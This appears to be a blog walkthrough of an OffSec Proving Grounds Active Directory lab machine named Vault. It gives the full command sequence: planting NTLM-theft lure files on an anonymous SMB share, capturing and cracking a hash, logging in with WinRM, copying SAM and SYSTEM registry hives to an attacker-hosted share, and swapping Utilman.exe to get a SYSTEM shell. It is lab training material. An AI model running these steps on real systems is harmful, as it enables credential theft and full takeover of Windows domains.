---
layout: post
title: A walkthrough of Offsec Proving grounds machine Vault
by: Raymond Truong
description: A walkthrough of Offsec Proving grounds machine Vault
categories: [OSCP, Active Directory]
tags: [Active Directory, NTLM Theft]
---

## Nmap scan

As is customary, this box begins with an nmap scan of all ports and services.

```bash
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-10-21 01:39:44Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: vault.offsec, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: vault.offsec, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49673/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc         Microsoft Windows RPC
49679/tcp open  msrpc         Microsoft Windows RPC
49703/tcp open  msrpc         Microsoft Windows RPC
49805/tcp open  msrpc         Microsoft Windows RPC
```

This is a very watered down version of the original output for brevity's sake.

## SMB null auth checks

SMB is open so I will check to see if I'm able to null authenticate to any shares on it. 

```bash
smbclient -L //$IP/ -U anonymous
```

![SMB null auth](/assets/img/vault/vault_smb_null.png)

There is a share called DocumentsShare which is definitely not default so I will try and null authenticate there.

```bash
smbclient //$IP/DocumentsShare -U anonymous
smb:> dir
```

![smb_documentshare](/assets/img/vault/vault_smb_documentshare.png)

This shows that I can get in, but I should try and see if I can put anything into the folder.

```bash
touch test
smbclient //$IP/DocumentsShare -U anonymous
smb: > mput test
smb: > dir
```

![smb_put_test](/assets/img/vault/vault_smb_put_test.png)

This shows I can put in the machine, I will try and perform ntlm theft. This github repo [here](https://github.com/Greenwolf/ntlm_theft) by Greenwolf allows me to create a lot of files to perform NTLM theft.

### NTLM Theft

```bash
python3 /opt/ntlm_theft/ntlm_theft.py -g all -s 192.168.45.165 -f lure2
```

![vault ntlm file creation](/assets/img/vault/vault_file_creation.png)

With all of these files, I will put them all onto the share, run responder and attempt to capture the hash. Note that the IP 192.168.45.165 is my local attacking machine IP.

```bash
smbclient //$IP/DocumentsShare -U anonymous
smb:>mput *
```

![put ntlm theft files](/assets/img/vault/vault_put_ntlmtheft_files.png)

Over on local I run responder and capture a hash.

```bash
sudo responder -i tun0
```

![vault_hash](/assets/img/vault/vault_hash.png)

## Cracking the hash

Using John the Ripper I crack the hash with the below commands after first putting the hash into a txt file called 'hash'.

```bash
echo 'anirudh::VAULT:ea988cd090e93dd5:7DFC1CB6941E13989FADEF46FFDC78B8:010100000000000080427FFE6F61DD017AA061C79DF472CA0000000002000800380045004B00450001001E00570049004E002D00480039004D0056004E004500440033004C003200560004003400570049004E002D00480039004D0056004E004500440033004C00320056002E00380045004B0045002E004C004F00430041004C0003001400380045004B0045002E004C004F00430041004C0005001400380045004B0045002E004C004F00430041004C000700080080427FFE6F61DD01060004000200000008003000300000000000000001000000002000001830F0C706803F0173332094F5B2BB5FB0C4DAD79922348512363CC7DC51C8100A001000000000000000000000000000000000000900260063006900660073002F003100390032002E003100360038002E00340035002E003100360035000000000000000000' >> hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```
![vault_john](/assets/img/vault/vault_john.png)

**The password is 'SecureHM', it may be hard to see on the image.**

I check his perms and see he can winrm into the machine.

```bash
nxc smb $IP -u anirudh -p SecureHM --shares
nxc smb $IP -u anirudh -p SecureHM --users
nxc winrm $IP -u anirudh -p SecureHM
```

![vault_rights](/assets/img/vault/vault_rights.png)

## As user Anirudh

I confirm that the user has winrm privileges so I will get onto the machine with the following command using evil-winrm.

```bash
evil-winrm -i $IP -u anirudh -p SecureHM
```

![vault_winrm](/assets/img/vault/vault_winrm.png)

I begin enumeration, as is the case on Windows and AD machines, the best first command to run is the below one.

```powershell
whoami /all
```

![vault_whoami](/assets/img/vault/vault_whoami.png)

I can see SeBackup and SeRestore privileges so I will follow these. I can download the sam hive and the system hive on the machine with these, in order to do that I will host an SMB share on my local and mount it to the remote machine.

### SeBackup SeRestore

SMB share.

```bash
impacket-smbserver share /home/the_lotus/Documents/offsec/AD/vault -smb2support
```

```powershell
reg save hklm\sam C:\temp\sam.hive
reg save hklm\system C:\temp\system.hive
copy sam.hive \\192.168.45.165\share\sam.hive
copy system.hive \\192.168.45.165\share\system.hive
```

The above downloads the sam.hive as well as the system.hive to my local. I disply the contents with Impacket's SecretsDump.

```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```

![vault secretsdump](/assets/img/vault/vault_secretsdump.png)

To my surpise this down'st work and doesn't allow me into the machine. 

```bash
evil-winrm -i $IP -u administrator -H 608339ddc8f434ac21945e026887dc36
```

![winrm_fail](/assets/img/vault/vault_fail.png)

Let's instead try the SeRestorePrivilege by overwriting the utilman.exe file.

```powershell
cd C:\Windows\system32
mv Utilman.exe Utilman.old
mv cmd.exe Utilman.exe
```
![winrm_utilman](/assets/img/vault/vault_utilman.png)


With this, login via rdesktop to the machine, from there press 'Win + u' and a terminal will pop up as nt authority/system.

![winrm_nt_authority](/assets/img/vault/vault_ntauthority.png)